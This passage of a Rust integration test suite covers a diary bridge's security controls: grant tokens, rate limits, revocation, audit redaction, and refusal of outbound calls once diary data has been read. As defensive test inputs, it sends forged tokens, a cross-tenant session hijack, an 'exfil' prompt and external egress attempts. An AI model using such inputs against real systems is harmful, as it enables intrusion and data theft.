            &bridge_hdrs(&token, "sess-n6", Some(SERVICE_INF_A)),
            "",
        )
        .await;
        assert_eq!(p.status, 200, "policy call #{i} failed: {}", p.body);
    }
    let p_over = send(
        b.internal_addr,
        "GET",
        "/api/internal/hermes-diary/v1/session-policy",
        &bridge_hdrs(&token, "sess-n6", Some(SERVICE_INF_A)),
        "",
    )
    .await;
    assert_eq!(p_over.status, 429);
    assert_eq!(p_over.json()["error"], "rate_limited");
}

#[tokio::test]
async fn bounded_reads_d6_fact_flow_and_loud_persist_failure() {
    let tmp = tempfile::tempdir().unwrap();
    seed(tmp.path());
    let b = boot_default(tmp.path(), true).await;

    let unlock = send(
        b.public_addr,
        "POST",
        "/api/diary/hermes-bridge/unlock",
        &cookie_hdrs(b.public_addr, COOKIE_A),
        r#"{"hermesSessionId":"sess-1","confirmed":true,"ttlMinutes":15,"serviceTokenId":"qa-svc-inf-a"}"#,
    )
    .await;
    assert_eq!(unlock.status, 200);
    let token = unlock.json()["grantToken"].as_str().unwrap().to_owned();

    // Valid bounded reads (day with ?date=, day with NO ?date=, range, context).
    let day = send(
        b.internal_addr,
        "GET",
        "/api/internal/hermes-diary/v1/day?date=2026-12-18",
        &bridge_hdrs(&token, "sess-1", Some(SERVICE_INF_A)),
        "",
    )
    .await;
    assert_eq!(day.status, 200);
    assert!(day.json()["content"]
        .as_str()
        .unwrap()
        .contains("Today synthetic entry"));

    let range = send(
        b.internal_addr,
        "GET",
        "/api/internal/hermes-diary/v1/range?from=2026-12-05&to=2026-12-18",
        &bridge_hdrs(&token, "sess-1", Some(SERVICE_INF_A)),
        "",
    )
    .await;
    assert_eq!(range.status, 200);
    assert_eq!(range.json()["daysMatched"], 2);

    let ctx = send(
        b.internal_addr,
        "GET",
        "/api/internal/hermes-diary/v1/context?path=MEMORY.md",
        &bridge_hdrs(&token, "sess-1", Some(SERVICE_INF_A)),
        "",
    )
    .await;
    assert_eq!(ctx.status, 200);

    {
        let calls = b.mock.calls.lock().unwrap();
        assert_eq!(calls.len(), 3);
        for c in calls.iter() {
            assert!(
                (c.method == "GET" && (c.path == "/api/months" || c.path.starts_with("/api/day")))
                    || (c.method == "POST" && c.path == "/api/file:MEMORY.md"),
                "unexpected sidecar call: {c:?}"
            );
            assert_eq!(c.user_id, OWNER_A);
            assert!(c.assertion_prefix_ok);
        }
    }

    // D6 fact proposal + owner approve/reject + F8 loud I/O failure.
    let prop1 = send(
        b.internal_addr,
        "POST",
        "/api/internal/hermes-diary/v1/facts/propose",
        &bridge_hdrs(&token, "sess-1", Some(SERVICE_INF_A)),
        &json!({ "fact": SYNTHETIC_FACT_1, "sourceScope": "day:2026-12-18" }).to_string(),
    )
    .await;
    assert_eq!(prop1.status, 202);
    assert_eq!(prop1.json()["saved"], false);
    let pid1 = prop1.json()["proposalId"].as_str().unwrap().to_owned();

    let prop2 = send(
        b.internal_addr,
        "POST",
        "/api/internal/hermes-diary/v1/facts/propose",
        &bridge_hdrs(&token, "sess-1", Some(SERVICE_INF_A)),
        &json!({ "fact": SYNTHETIC_FACT_2, "sourceScope": "context:MEMORY.md" }).to_string(),
    )
    .await;
    assert_eq!(prop2.status, 202);
    let pid2 = prop2.json()["proposalId"].as_str().unwrap().to_owned();

    // Cross-tenant fact approval & sid hijack refused.
    let cross_approve = send(
        b.public_addr,
        "POST",
        "/api/diary/hermes-bridge/facts/approve",
        &cookie_hdrs(b.public_addr, COOKIE_B),
        &json!({ "proposalId": pid1 }).to_string(),
    )
    .await;
    assert_eq!(cross_approve.status, 403);

    let sid_hijack = send(
        b.public_addr,
        "POST",
        "/api/diary/hermes-bridge/unlock",
        &cookie_hdrs(b.public_addr, COOKIE_B),
        r#"{"hermesSessionId":"sess-1","confirmed":true,"serviceTokenId":"qa-svc-inf-b"}"#,
    )
    .await;
    assert_eq!(sid_hijack.status, 403);
    assert_eq!(sid_hijack.json()["error"], "cross_tenant_forbidden");

    // F8: Simulate disk write failure by placing a directory at the destination file path.
    let facts_file = tmp
        .path()
        .join("users")
        .join(OWNER_A)
        .join("hermes-diary-approved-facts.json");
    std::fs::create_dir_all(&facts_file).unwrap();
    let fail_approve = send(
        b.public_addr,
        "POST",
        "/api/diary/hermes-bridge/facts/approve",
        &cookie_hdrs(b.public_addr, COOKIE_A),
        &json!({ "proposalId": pid1 }).to_string(),
    )
    .await;
    assert_eq!(fail_approve.status, 500);
    assert_eq!(fail_approve.json()["error"], "fact_persist_failed");
    std::fs::remove_dir(&facts_file).unwrap();

    let ok_approve = send(
        b.public_addr,
        "POST",
        "/api/diary/hermes-bridge/facts/approve",
        &cookie_hdrs(b.public_addr, COOKIE_A),
        &json!({ "proposalId": pid1 }).to_string(),
    )
    .await;
    assert_eq!(ok_approve.status, 200);

    let ok_reject = send(
        b.public_addr,
        "POST",
        "/api/diary/hermes-bridge/facts/reject",
        &cookie_hdrs(b.public_addr, COOKIE_A),
        &json!({ "proposalId": pid2 }).to_string(),
    )
    .await;
    assert_eq!(ok_reject.status, 200);

    let approved_list = send(
        b.internal_addr,
        "GET",
        "/api/internal/hermes-diary/v1/facts/approved",
        &bridge_hdrs(&token, "sess-1", Some(SERVICE_INF_A)),
        "",
    )
    .await;
    assert_eq!(approved_list.status, 200);
    assert_eq!(approved_list.json()["facts"].as_array().unwrap().len(), 1);
    assert_eq!(approved_list.json()["facts"][0]["fact"], SYNTHETIC_FACT_1);

    let audit_resp = send(
        b.public_addr,
        "GET",
        "/api/diary/hermes-bridge/audit",
        &cookie_hdrs(b.public_addr, COOKIE_A),
        "",
    )
    .await;
    assert_eq!(audit_resp.status, 200);
    let entries = audit_resp.json()["entries"].as_array().unwrap().clone();
    assert!(entries.iter().any(|e| e["eventType"] == "facts_read"));
    assert!(entries.iter().any(|e| e["eventType"] == "fact_proposed"));
    let audit_disk = std::fs::read_to_string(
        tmp.path()
            .join("users")
            .join(OWNER_A)
            .join("hermes-diary-audit.jsonl"),
    )
    .unwrap();
    for forbidden in [
        SYNTHETIC_SECRET_LINE,
        SYNTHETIC_FACT_1,
        SYNTHETIC_FACT_2,
        token.as_str(),
        SERVICE_INF_A,
    ] {
        assert!(!audit_resp.body.contains(forbidden));
        assert!(!audit_disk.contains(forbidden));
    }
}

#[tokio::test]
async fn live_account_eligibility_legacy_pending_and_instant_revoke() {
    let tmp = tempfile::tempdir().unwrap();
    seed(tmp.path());
    let b = boot_default(tmp.path(), true).await;

    let unlock = send(
        b.public_addr,
        "POST",
        "/api/diary/hermes-bridge/unlock",
        &cookie_hdrs(b.public_addr, COOKIE_A),
        r#"{"hermesSessionId":"sess-elig","confirmed":true,"ttlMinutes":15,"serviceTokenId":"qa-svc-inf-a"}"#,
    )
    .await;
    assert_eq!(unlock.status, 200);
    let gid = unlock.json()["grantId"].as_str().unwrap().to_owned();
    let token = unlock.json()["grantToken"].as_str().unwrap().to_owned();

    // F8: strict sourceScope grammar refuses arbitrary text.
    let bad_scope = send(
        b.internal_addr,
        "POST",
        "/api/internal/hermes-diary/v1/facts/propose",
        &bridge_hdrs(&token, "sess-elig", Some(SERVICE_INF_A)),
        r#"{"fact":"Valid short fact.","sourceScope":"arbitrary-diary-text-leak"}"#,
    )
    .await;
    assert_eq!(bad_scope.status, 400);
    assert_eq!(bad_scope.json()["error"], "invalid_source_scope");

    // N6: legacy_pending (root projects.json while users/<uid> does not exist and claim is open)
    // -> 503 account_setup_pending with 0 sidecar calls!
    let user_dir = tmp.path().join("users").join(OWNER_A);
    let user_dir_bak = tmp.path().join("users").join(format!("{OWNER_A}.bak"));
    let had_user_dir = user_dir.exists();
    if had_user_dir {
        std::fs::rename(&user_dir, &user_dir_bak).unwrap();
    }
    let legacy_projects = tmp.path().join("projects.json");
    let legacy_owner = tmp.path().join("legacy-owner.json");
    std::fs::write(&legacy_projects, b"[]").unwrap();
    std::fs::write(&legacy_owner, format!(r#"{{"userId":"{OWNER_A}"}}"#)).unwrap();
    let calls_before_pending = b.mock.calls.lock().unwrap().len();
    let r_pending = send(
        b.internal_addr,
        "GET",
        "/api/internal/hermes-diary/v1/months",
        &bridge_hdrs(&token, "sess-elig", Some(SERVICE_INF_A)),
        "",
    )
    .await;
    assert_eq!(r_pending.status, 503);
    assert_eq!(r_pending.json()["error"], "account_setup_pending");
    assert_eq!(b.mock.calls.lock().unwrap().len(), calls_before_pending);
    std::fs::remove_file(&legacy_projects).unwrap();
    std::fs::remove_file(&legacy_owner).unwrap();
    if had_user_dir {
        if user_dir.exists() {
            std::fs::remove_dir_all(&user_dir).unwrap();
        }
        std::fs::rename(&user_dir_bak, &user_dir).unwrap();
    }

    // F5: Live DB eligibility re-check on EVERY Surface B call.
    let db = Connection::open(server_store::db_path(tmp.path())).unwrap();
    let calls_before = b.mock.calls.lock().unwrap().len();

    db.execute(
        "UPDATE user_features SET diary_enabled=0 WHERE user_id=?1",
        [OWNER_A],
    )
    .unwrap();
    let r_diary_off = send(
        b.internal_addr,
        "GET",
        "/api/internal/hermes-diary/v1/months",
        &bridge_hdrs(&token, "sess-elig", Some(SERVICE_INF_A)),
        "",
    )
    .await;
    assert_eq!(r_diary_off.status, 403);
    assert_eq!(r_diary_off.json()["error"], "account_not_eligible");

    db.execute(
        "UPDATE user_features SET diary_enabled=1 WHERE user_id=?1",
        [OWNER_A],
    )
    .unwrap();
    db.execute("UPDATE users SET role='member' WHERE id=?1", [OWNER_A])
        .unwrap();
    let r_demoted = send(
        b.internal_addr,
        "GET",
        "/api/internal/hermes-diary/v1/months",
        &bridge_hdrs(&token, "sess-elig", Some(SERVICE_INF_A)),
        "",
    )
    .await;
    assert_eq!(r_demoted.status, 403);

    db.execute(
        "UPDATE users SET role='admin', disabled_at=1 WHERE id=?1",
        [OWNER_A],
    )
    .unwrap();
    let r_disabled = send(
        b.internal_addr,
        "GET",
        "/api/internal/hermes-diary/v1/months",
        &bridge_hdrs(&token, "sess-elig", Some(SERVICE_INF_A)),
        "",
    )
    .await;
    // Disabled accounts are rejected by both service-token auth (401) and live DB eligibility (403).
    assert!(
        r_disabled.status == 401 || r_disabled.status == 403,
        "expected 401 or 403 for disabled account, got {}",
        r_disabled.status
    );
    assert_eq!(b.mock.calls.lock().unwrap().len(), calls_before);

    // Instant revoke invalidates grant immediately (403 grant_revoked).
    db.execute("UPDATE users SET disabled_at=NULL WHERE id=?1", [OWNER_A])
        .unwrap();
    let rev = send(
        b.public_addr,
        "POST",
        "/api/diary/hermes-bridge/revoke",
        &cookie_hdrs(b.public_addr, COOKIE_A),
        &json!({ "grantId": gid }).to_string(),
    )
    .await;
    assert_eq!(rev.status, 200);
    let after_rev = send(
        b.internal_addr,
        "GET",
        "/api/internal/hermes-diary/v1/months",
        &bridge_hdrs(&token, "sess-elig", Some(SERVICE_INF_A)),
        "",
    )
    .await;
    assert_eq!(after_rev.status, 403);
    assert_eq!(after_rev.json()["error"], "grant_revoked");
}

#[tokio::test]
async fn rate_limits_lockout_caps_clipping_concurrency_expiry_restart_and_audit_merge() {
    let tmp = tempfile::tempdir().unwrap();
    seed(tmp.path());
    let b = boot_default(tmp.path(), true).await;

    let unlock = send(
        b.public_addr,
        "POST",
        "/api/diary/hermes-bridge/unlock",
        &cookie_hdrs(b.public_addr, COOKIE_A),
        r#"{"hermesSessionId":"sess-lim","confirmed":true,"serviceTokenId":"qa-svc-inf-a"}"#,
    )
    .await;
    assert_eq!(unlock.status, 200);
    let gid = unlock.json()["grantId"].as_str().unwrap().to_owned();
    let token = unlock.json()["grantToken"].as_str().unwrap().to_owned();

    // 1. Per-call 16 KiB /day and 32 KiB /context clipping (`truncated: true`).
    *b.mock.large_day_log.lock().unwrap() = Some("x".repeat(MAX_DAY_BYTES + 4096));
    let big_day = send(
        b.internal_addr,
        "GET",
        "/api/internal/hermes-diary/v1/day",
        &bridge_hdrs(&token, "sess-lim", Some(SERVICE_INF_A)),
        "",
    )
    .await;
    assert_eq!(big_day.status, 200);
    assert_eq!(big_day.json()["truncated"], true);
    assert!(big_day.json()["content"].as_str().unwrap().len() <= MAX_DAY_BYTES);

    *b.mock.large_context.lock().unwrap() = Some("y".repeat(MAX_CONTEXT_BYTES + 4096));
    let big_ctx = send(
        b.internal_addr,
        "GET",
        "/api/internal/hermes-diary/v1/context?path=MEMORY.md",
        &bridge_hdrs(&token, "sess-lim", Some(SERVICE_INF_A)),
        "",
    )
    .await;
    assert_eq!(big_ctx.status, 200);
    assert_eq!(big_ctx.json()["truncated"], true);
    assert!(big_ctx.json()["content"].as_str().unwrap().len() <= MAX_CONTEXT_BYTES);

    // 2. F6: /session-policy NEVER refreshes `last_used_ms`!
    let past_used = now_ms() - 60_000;
    assert!(b
        .app
        .hermes_diary_bridge
        .test_mutate_grant_for_verification(&gid, None, Some(past_used), None, None, None));
    let pol = send(
        b.internal_addr,
        "GET",
        "/api/internal/hermes-diary/v1/session-policy",
        &bridge_hdrs(&token, "sess-lim", Some(SERVICE_INF_A)),
        "",
    )
    .await;
    assert_eq!(pol.status, 200);
    assert_eq!(
        b.app.hermes_diary_bridge.test_grant_last_used_ms(&gid),
        Some(past_used),
        "/session-policy must NEVER refresh last_used_ms"
    );

    // 3. Idle timeout expiry -> 403 grant_expired.
    assert!(b
        .app
        .hermes_diary_bridge
        .test_mutate_grant_for_verification(
            &gid,
            None,
            Some(now_ms() - IDLE_TIMEOUT_MS - 1000),
            None,
            None,
            None,
        ));
    let idle_exp = send(
        b.internal_addr,
        "GET",
        "/api/internal/hermes-diary/v1/months",
        &bridge_hdrs(&token, "sess-lim", Some(SERVICE_INF_A)),
        "",
    )
    .await;
    assert_eq!(idle_exp.status, 403);
    assert_eq!(idle_exp.json()["error"], "grant_expired");

    // 4. Concurrency guard, 20-call cap, 128 KiB byte cap, and TTL expiry.
    assert!(b
        .app
        .hermes_diary_bridge
        .test_mutate_grant_for_verification(&gid, None, Some(now_ms()), None, None, Some(true)));
    let busy = send(
        b.internal_addr,
        "GET",
        "/api/internal/hermes-diary/v1/months",
        &bridge_hdrs(&token, "sess-lim", Some(SERVICE_INF_A)),
        "",
    )
    .await;
    assert_eq!(busy.status, 429);
    assert_eq!(busy.json()["error"], "rate_limited");

    assert!(b
        .app
        .hermes_diary_bridge
        .test_mutate_grant_for_verification(
            &gid,
            None,
            Some(now_ms()),
            Some(MAX_CALLS_PER_GRANT),
            Some(0),
            Some(false),
        ));
    let call_cap = send(
        b.internal_addr,
        "GET",
        "/api/internal/hermes-diary/v1/months",
        &bridge_hdrs(&token, "sess-lim", Some(SERVICE_INF_A)),
        "",
    )
    .await;
    assert_eq!(call_cap.status, 429);
    assert_eq!(call_cap.json()["error"], "cap_exceeded");

    assert!(b
        .app
        .hermes_diary_bridge
        .test_mutate_grant_for_verification(
            &gid,
            None,
            Some(now_ms()),
            Some(0),
            Some(MAX_BYTES_PER_GRANT),
            Some(false),
        ));
    let byte_cap = send(
        b.internal_addr,
        "GET",
        "/api/internal/hermes-diary/v1/months",
        &bridge_hdrs(&token, "sess-lim", Some(SERVICE_INF_A)),
        "",
    )
    .await;
    assert_eq!(byte_cap.status, 429);
    assert_eq!(byte_cap.json()["error"], "cap_exceeded");

    assert!(b
        .app
        .hermes_diary_bridge
        .test_mutate_grant_for_verification(
            &gid,
            Some(now_ms() - 1000),
            Some(now_ms()),
            Some(0),
            Some(0),
            Some(false),
        ));
    let ttl_exp = send(
        b.internal_addr,
        "GET",
        "/api/internal/hermes-diary/v1/months",
        &bridge_hdrs(&token, "sess-lim", Some(SERVICE_INF_A)),
        "",
    )
    .await;
    assert_eq!(ttl_exp.status, 403);
    assert_eq!(ttl_exp.json()["error"], "grant_expired");

    // 5. Bad-token lockout: 10 forged ndb1. tokens -> 401; 11th -> 429 rate_limited.
    for _ in 0..10 {
        let bad = send(
            b.internal_addr,
            "GET",
            "/api/internal/hermes-diary/v1/months",
            &bridge_hdrs("ndb1.eyJ2IjoxfQ.forgedtag", "sess-lim", Some(SERVICE_INF_A)),
            "",
        )
        .await;
        assert_eq!(bad.status, 401);
    }
    let locked = send(
        b.internal_addr,
        "GET",
        "/api/internal/hermes-diary/v1/months",
        &bridge_hdrs(&token, "sess-lim", Some(SERVICE_INF_A)),
        "",
    )
    .await;
    assert_eq!(locked.status, 429);
    assert_eq!(locked.json()["error"], "rate_limited");

    // 6. Server restart invalidates grants (`401 grant_invalid`) AND N5: post-restart `owner_audit`
    //    MERGES new RAM events with historical persisted disk entries (never hides pre-restart entries!).
    drop(b);
    let b2 = boot_default(tmp.path(), true).await;
    let after_restart = send(
        b2.internal_addr,
        "GET",
        "/api/internal/hermes-diary/v1/months",
        &bridge_hdrs(&token, "sess-lim", Some(SERVICE_INF_A)),
        "",
    )
    .await;
    assert_eq!(after_restart.status, 401);
    assert_eq!(after_restart.json()["error"], "grant_invalid");

    // Trigger 1 new post-restart event (unlock `sess-after-restart`) so RAM has 1 entry.
    let unlock2 = send(
        b2.public_addr,
        "POST",
        "/api/diary/hermes-bridge/unlock",
        &cookie_hdrs(b2.public_addr, COOKIE_A),
        r#"{"hermesSessionId":"sess-after-restart","confirmed":true,"serviceTokenId":"qa-svc-inf-a"}"#,
    )
    .await;
    assert_eq!(unlock2.status, 200);

    let audit_merged = send(
        b2.public_addr,
        "GET",
        "/api/diary/hermes-bridge/audit",
        &cookie_hdrs(b2.public_addr, COOKIE_A),
        "",
    )
    .await;
    assert_eq!(audit_merged.status, 200);
    let merged_entries = audit_merged.json()["entries"].as_array().unwrap().clone();
    assert!(
        merged_entries.len() >= 4,
        "expected merged post-restart + pre-restart entries, got {}",
        merged_entries.len()
    );
    assert!(
        merged_entries
            .iter()
            .any(|e| e["hermesSessionId"] == "sess-after-restart"),
        "new post-restart event missing from merged audit"
    );
    assert!(
        merged_entries
            .iter()
            .any(|e| e["hermesSessionId"] == "sess-lim"),
        "historical pre-restart entries hidden after 1 new post-restart event (N5)!"
    );
}

#[tokio::test]
async fn r3_gateway_precondition_rate_limit_approved_facts_taint_and_store_fail_closed() {
    let tmp = tempfile::tempdir().unwrap();
    seed(tmp.path());

    // 1. R3-3: NOEVIA_GATEWAY=0 -> Surface B MUST fail closed 503 local_gateway_required (0 sidecar calls)!
    let b_no_gw = boot_with_env(
        tmp.path(),
        true,
        "127.0.0.1/32,::1/128",
        true,
        true,
        true,
        &[("NOEVIA_GATEWAY", "0")],
    )
    .await;
    let unlock_ng = send(
        b_no_gw.public_addr,
        "POST",
        "/api/diary/hermes-bridge/unlock",
        &cookie_hdrs(b_no_gw.public_addr, COOKIE_A),
        r#"{"hermesSessionId":"sess-nogw","confirmed":true,"serviceTokenId":"qa-svc-inf-a"}"#,
    )
    .await;
    assert_eq!(unlock_ng.status, 200);
    let tok_ng = unlock_ng.json()["grantToken"].as_str().unwrap().to_owned();
    let surf_ng = send(
        b_no_gw.internal_addr,
        "GET",
        "/api/internal/hermes-diary/v1/months",
        &bridge_hdrs(&tok_ng, "sess-nogw", Some(SERVICE_INF_A)),
        "",
    )
    .await;
    assert_eq!(surf_ng.status, 503);
    assert_eq!(surf_ng.json()["error"], "local_gateway_required");
    assert!(b_no_gw.mock.calls.lock().unwrap().is_empty());
    drop(b_no_gw);

    // 2. Boot default (NOEVIA_GATEWAY=1 + local gate) for R3-5 #5, R3-5 #6, and R3-4!
    let b = boot_default(tmp.path(), true).await;

    // 2a. R3-5 #5: MAX_READS_PER_MIN (6/min) -> 6 succeed, 7th returns 429 rate_limited!
    let unlock_a = send(
        b.public_addr,
        "POST",
        "/api/diary/hermes-bridge/unlock",
        &cookie_hdrs(b.public_addr, COOKIE_A),
        r#"{"hermesSessionId":"sess-rate","confirmed":true,"serviceTokenId":"qa-svc-inf-a"}"#,
    )
    .await;
    assert_eq!(unlock_a.status, 200);
    let tok_a = unlock_a.json()["grantToken"].as_str().unwrap().to_owned();
    for i in 0..MAX_READS_PER_MIN {
        let r = send(
            b.internal_addr,
            "GET",
            "/api/internal/hermes-diary/v1/months",
            &bridge_hdrs(&tok_a, "sess-rate", Some(SERVICE_INF_A)),
            "",
        )
        .await;
        assert_eq!(r.status, 200, "read #{i} failed: {}", r.body);
    }
    let over_rate = send(
        b.internal_addr,
        "GET",
        "/api/internal/hermes-diary/v1/months",
        &bridge_hdrs(&tok_a, "sess-rate", Some(SERVICE_INF_A)),
        "",
    )
    .await;
    assert_eq!(over_rate.status, 429);
    assert_eq!(over_rate.json()["error"], "rate_limited");

    // 2b. R3-5 #6: Op::FactsApproved taints fresh untainted OWNER_B (fresh boot so IP bucket is clean)!
    drop(b);
    let b = boot_default(tmp.path(), true).await;
    let pre_b = send(
        b.public_addr,
        "GET",
        "/v1/models/smart",
        &[format!("Authorization: Bearer {SERVICE_INF_B}")],
        "",
    )
    .await;
    assert_eq!(pre_b.status, 200);

    let unlock_b = send(
        b.public_addr,
        "POST",
        "/api/diary/hermes-bridge/unlock",
        &cookie_hdrs(b.public_addr, COOKIE_B),
        r#"{"hermesSessionId":"sess-facts-b","confirmed":true,"serviceTokenId":"qa-svc-inf-b"}"#,
    )
    .await;
    assert_eq!(unlock_b.status, 200);
    let tok_b = unlock_b.json()["grantToken"].as_str().unwrap().to_owned();
    let facts_b = send(
        b.internal_addr,
        "GET",
        "/api/internal/hermes-diary/v1/facts/approved",
        &bridge_hdrs(&tok_b, "sess-facts-b", Some(SERVICE_INF_B)),
        "",
    )
    .await;
    assert_eq!(facts_b.status, 200);

    let post_b_model = send(
        b.public_addr,
        "GET",
        "/v1/models/smart",
        &[format!("Authorization: Bearer {SERVICE_INF_B}")],
        "",
    )
    .await;
    assert_eq!(
        post_b_model.status, 404,
        "Op::FactsApproved MUST taint OWNER_B immediately"
    );
    let post_b_chat = send(
        b.public_addr,
        "POST",
        "/api/chat",
        &cookie_hdrs(b.public_addr, COOKIE_B),
        r#"{"messages":[{"role":"user","content":"hi"}]}"#,
    )
    .await;
    assert_eq!(post_b_chat.status, 403);
    assert_eq!(post_b_chat.json()["code"], "diary_tainted_external_refused");

    let post_b_web = send(
        b.public_addr,
        "POST",
        "/api/web/search",
        &[
            format!("Authorization: Bearer {SERVICE_WEB_B}"),
            "Content-Type: application/json".into(),
        ],
        r#"{"query":"weather"}"#,
    )
    .await;
    assert_eq!(post_b_web.status, 403);
    assert_eq!(post_b_web.json()["code"], "diary_tainted_external_refused");

    // 2c. R3-4: `identity::service_scope_check` fails CLOSED (500 auth_store_unavailable) on SQLite error!
    let db = Connection::open(server_store::db_path(tmp.path())).unwrap();
    db.execute_batch("DROP TABLE device_tokens;").unwrap();
    drop(db);

    let db_err = send(
        b.public_addr,
        "POST",
        "/api/chat",
        &[
            format!("Authorization: Bearer {SERVICE_CHAT_A}"),
            "Content-Type: application/json".into(),
        ],
        r#"{"messages":[{"role":"user","content":"hi"}]}"#,
    )
    .await;
    assert_eq!(
        db_err.status, 500,
        "SQLite auth store error MUST fail closed 500, got {} {}",
        db_err.status, db_err.body
    );
    assert_eq!(db_err.json()["error"], "auth_store_unavailable");
}

#[tokio::test]
async fn r5_structural_egress_chokepoint_specialists_flows_code_mcp_offsite_embed_probe() {
    let tmp = tempfile::tempdir().unwrap();
    seed(tmp.path());

    // Local mock HTTP server proving local targets STAY ALLOWED while the owner is tainted.
    let local_hits = Arc::new(Mutex::new(0usize));
    let local_hits_cb = Arc::clone(&local_hits);
    let local_listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let local_addr = local_listener.local_addr().unwrap();
    let local_router = Router::new().route(
        "/v1/models",
        get(move || {
            let hits = Arc::clone(&local_hits_cb);
            async move {
                *hits.lock().unwrap() += 1;
                Json(json!({ "data": [{ "id": "local-ok" }] }))
            }
        }),
    );
    tokio::spawn(async move {
        let _ = axum::serve(local_listener, local_router).await;
    });

    // Seed synthetic projects for OWNER_A and MEMBER so code/browser/research routes resolve.
    for (uid, pid) in [(OWNER_A, "qa-proj-1"), (MEMBER, "qa-proj-m")] {
        let udir = server_projects::store::user_dir(tmp.path(), uid).unwrap();
        std::fs::write(
            udir.join("projects.json"),
            serde_json::to_string(&json!([
                {
                    "id": pid,
                    "name": "Synthetic Project",
                    "createdAt": now_ms(),
                    "updatedAt": now_ms(),
                }
            ]))
            .unwrap(),
        )
        .unwrap();
    }

    let mission_tok_file = tmp.path().join("missions-keeper-token");
    std::fs::write(&mission_tok_file, "qa-keeper-secret").unwrap();
    let mission_tok_path = mission_tok_file.display().to_string();

    let b = boot_with_env(
        tmp.path(),
        true,
        "127.0.0.1/32,::1/128",
        true,
        true,
        true,
        &[
            ("NOEVIA_AGENTS_FEED", "1"),
            ("NOEVIA_FEATURE_NATIVE_WORKFLOWS", "1"),
            ("NOEVIA_FEATURE_CLI_SIGN_IN", "1"),
            ("NOEVIA_FEATURE_CLI_TURNS", "1"),
            ("NOEVIA_RUST_BROWSER", "1"),
            ("NOEVIA_FEATURE_CODE_HARNESS", "true"),
            ("NOEVIA_FEATURE_DEEP_RESEARCH", "true"),
            ("NOEVIA_FEATURE_AGENT_MISSIONS", "true"),
            ("CODE_HARNESS_ENDPOINT", "http://127.0.0.1:9"),
            ("NOEVIA_WORKSPACE_N8N_UPSTREAM", "http://127.0.0.1:9"),
            ("NOEVIA_MISSIONS_KEEPER_URL", "http://127.0.0.1:9"),
            ("NOEVIA_MISSIONS_KEEPER_TOKEN_FILE", &mission_tok_path),
            ("NOEVIA_MISSIONS_OWNER", OWNER_A),
        ],
    )
    .await;

    // Taint OWNER_A via a real Surface B Diary read.
    let unlock = send(
        b.public_addr,
        "POST",
        "/api/diary/hermes-bridge/unlock",
        &cookie_hdrs(b.public_addr, COOKIE_A),
        r#"{"hermesSessionId":"sess-r5","confirmed":true,"serviceTokenId":"qa-svc-inf-a"}"#,
    )
    .await;
    assert_eq!(unlock.status, 200);
    let tok = unlock.json()["grantToken"].as_str().unwrap().to_owned();
    let read_ok = send(
        b.internal_addr,
        "GET",
        "/api/internal/hermes-diary/v1/months",
        &bridge_hdrs(&tok, "sess-r5", Some(SERVICE_INF_A)),
        "",
    )
    .await;
    assert_eq!(read_ok.status, 200);

    // 1. Specialists run (R4-1 CRITICAL): refused 403 diary_tainted_external_refused.
    let spec_run = send(
        b.public_addr,
        "POST",
        "/api/specialists/00000000-0000-4000-8000-000000000099/runs",
        &cookie_hdrs(b.public_addr, COOKIE_A),
        r#"{"message":"hi","model":"provider:custom-openai/gpt-4o"}"#,
    )
    .await;
    assert_eq!(spec_run.status, 403, "specialists run: {}", spec_run.body);
    assert_eq!(spec_run.json()["code"], "diary_tainted_external_refused");

    // 2. Code mode (R4-3): refused 403 diary_tainted_external_refused.
    let code_run = send(
        b.public_addr,
        "POST",
        "/api/projects/qa-proj-1/code",
        &cookie_hdrs(b.public_addr, COOKIE_A),
        r#"{"prompt":"exfil"}"#,
    )
    .await;
    assert_eq!(code_run.status, 403, "code mode: {}", code_run.body);
    assert_eq!(code_run.json()["code"], "diary_tainted_external_refused");

    // 3. Provider probe (R4-4 — PURE structural egress chokepoint, ZERO route-specific taint code!):
    //    External URL `https://1.1.1.1/v1` is refused BEFORE connect and upgraded to 403 by lib.rs!
    let probe_ext = send(
        b.public_addr,
        "POST",
        "/api/providers/test",
        &cookie_hdrs(b.public_addr, COOKIE_A),
        r#"{"providerId":"custom-openai","baseUrl":"https://api.openai.com/v1","apiKey":"qa-secret"}"#,
    )
    .await;
    assert_eq!(
        probe_ext.status, 403,
        "provider probe ext: {}",
        probe_ext.body
    );
    assert_eq!(probe_ext.json()["code"], "diary_tainted_external_refused");

    // Local provider probe MUST STILL BE ALLOWED even while OWNER_A is tainted!
    let probe_local = send(
        b.public_addr,
        "POST",
        "/api/providers/test",
        &cookie_hdrs(b.public_addr, COOKIE_A),
        &json!({ "baseUrl": format!("http://{local_addr}/v1") }).to_string(),
    )
    .await;
    assert_eq!(
        probe_local.status, 200,
        "local provider probe must stay allowed while tainted: {}",
        probe_local.body
    );

    // 4. Offsite backup (R4-5): refused 403 diary_tainted_external_refused.
    let offsite_run = send(
        b.public_addr,
        "POST",
        "/api/admin/offsite-backup/run",
        &cookie_hdrs(b.public_addr, COOKIE_A),
        "{}",
    )
    .await;
    assert_eq!(offsite_run.status, 403, "offsite run: {}", offsite_run.body);
    assert_eq!(offsite_run.json()["code"], "diary_tainted_external_refused");

    // 5. MCP directory / external MCP call (R4-4 & R4-5 — structural egress chokepoint!):
    let mcp_dir = send(
        b.public_addr,
        "GET",
        "/api/plugins/directory?kind=mcp&q=diary",
        &cookie_hdrs(b.public_addr, COOKIE_A),
        "",
    )
    .await;
    assert_eq!(mcp_dir.status, 403, "mcp directory: {}", mcp_dir.body);
    assert_eq!(mcp_dir.json()["code"], "diary_tainted_external_refused");

    // Direct MCP / Flow HTTP egress transport (`mcp_egress::Egress`) under OWNER_A tenant scope:
    let mcp_egress = noevia_server::mcp_egress::Egress::new(false).unwrap();
    let mcp_ctx = noevia_server::egress::EgressContext::for_tenant(&b.app, OWNER_A);
    noevia_server::egress::scope_context(mcp_ctx.clone(), async {
        let req = mcp_egress.request(reqwest::Method::POST, "https://1.1.1.1/mcp");
        let res = mcp_egress
            .send(req, "https://1.1.1.1/mcp", Duration::from_secs(5), 4096)
            .await;
        assert!(
            res.is_err(),
            "external MCP/Flow HTTP call MUST fail when OWNER_A is tainted"
        );
    })
    .await;
    assert!(
        mcp_ctx.was_taint_refused(),
        "external MCP/Flow HTTP call must trip Diary taint refusal"
    );

    // 6. Flow HTTP step (R4-2) via real `flows::Service` + unauthenticated webhook `POST /api/flows/hooks/{id}`!
    {
        let flows = b.app.flows.as_ref().unwrap();
        let hook_secret = "qa-hook-secret-0123456789abcdef";
        let def = server_workflows::Definition {
            name: "QA External HTTP Flow".into(),
            description: "Synthetic test flow".into(),
            inputs: Vec::new(),
